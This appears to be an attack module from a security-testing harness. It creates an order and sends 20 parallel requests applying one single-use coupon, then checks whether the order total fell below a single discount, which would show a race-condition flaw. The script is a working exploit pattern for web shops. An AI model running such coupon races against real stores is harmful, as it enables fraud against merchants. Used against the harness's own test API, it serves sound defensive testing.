"""Coupon race: 20 parallel applications of one single-use coupon on the attacker's own order.

Harm = the order total ends below one discount (judged from the owner's re-read of the order).
"""
from concurrent.futures import ThreadPoolExecutor

from traffic.attacks._common import Actors, Api, outcome, variant

ATTACKER = "u-acme-c1"
CODE = "WELCOME10"
PERCENT = 10
PARALLEL = 20


def run(api: Api | None = None) -> dict:
    api = api or Api()
    actors = Actors(api)
    me = actors.token(ATTACKER)

    made = actors.api.probe("POST", "/orders", token=me, json={"items": [{"product_id": "p-2", "qty": 1}]})
    if not made.ok or not isinstance(made.body, dict):
        raise RuntimeError("could not create the attacker's order")
    oid, total = made.body["id"], made.body["total"]
    expected = total - total * PERCENT // 100

    def apply(_):
        return api.request("POST", "/coupons/apply", token=me, json={"order_id": oid, "code": CODE})

    with ThreadPoolExecutor(max_workers=PARALLEL) as pool:
        replies = list(pool.map(apply, range(PARALLEL)))

    after = actors.api.probe("GET", f"/orders/{oid}", token=me)
    final = after.body.get("total") if after.ok and isinstance(after.body, dict) else total
    return outcome([variant(f"{PARALLEL} parallel applies of one coupon",
                            any(r.refused for r in replies), final < expected)], api)
